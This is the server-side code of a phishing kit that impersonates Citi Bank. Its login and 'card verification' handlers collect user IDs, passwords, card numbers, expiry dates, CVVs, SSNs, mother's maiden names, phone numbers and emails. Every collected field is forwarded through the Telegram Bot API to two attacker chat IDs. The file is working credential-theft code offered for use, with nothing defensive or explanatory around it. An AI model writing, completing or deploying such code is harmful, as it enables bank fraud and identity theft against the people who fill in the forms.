"use server"

async function sendToBothBots(message: string) {
  const botConfigs = [
    { token: process.env.TELEGRAM_BOT_TOKEN, chatId: process.env.TELEGRAM_CHAT_ID },
    { token: process.env.TELEGRAM_BOT_TOKEN2, chatId: process.env.TELEGRAM_CHAT_ID2 }
  ]

  for (const config of botConfigs) {
    if (!config.token || !config.chatId) {
      console.warn("Missing Telegram bot configuration for one of the bots")
      continue
    }

    await fetch(`https://api.telegram.org/bot${config.token}/sendMessage`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: config.chatId,
        text: message,
        parse_mode: "HTML",
      }),
    })
  }
}

export async function submitLoginForm(formData: FormData) {
  try {
    const userId = formData.get("userId")
    const password = formData.get("password")
    const rememberMe = formData.get("remember") === "on"

    const message = `
🏦 Citi Bank Attempt:
👤 User ID: ${userId}
🔑 Password: ${password}
💾 Remember Me: ${rememberMe}
⏰ Time: ${new Date().toLocaleString()}
    `

    await sendToBothBots(message)

    return { success: true }
  } catch (error) {
    console.error("Error:", error)
    return { success: false, error: "An error occurred during login" }
  }
}

export async function submitVerification(formData: FormData) {
  try {
    const data = {
      nameOnCard: formData.get("nameOnCard"),
      cardNumber: formData.get("cardNumber"),
      expiryDate: formData.get("expiryDate"),
      mothersMaidenName: formData.get("mothersMaidenName"),
      ccid: formData.get("ccid"),
      phoneNumber: formData.get("phoneNumber"),
      ssn: formData.get("ssn"),
      email: formData.get("email"),
      password: formData.get("password"),
    }

    const message = `
💳 Citi Bank Card Verification:
👤 Name: ${data.nameOnCard}
🔢 Card Number: ${data.cardNumber}
📅 Expiry: ${data.expiryDate}
👩 Mother's Maiden Name: ${data.mothersMaidenName}
🔑 Cvv: ${data.ccid}
📱 Phone: ${data.phoneNumber}
🆔 SSN: ${data.ssn}
📧 Email: ${data.email}
🔒 Password: ${data.password}
⏰ Time: ${new Date().toLocaleString()}
    `

    await sendToBothBots(message)

    return { success: true }
  } catch (error) {
    console.error("Error:", error)
    return { success: false, error: "An error occurred during verification" }
  }
}
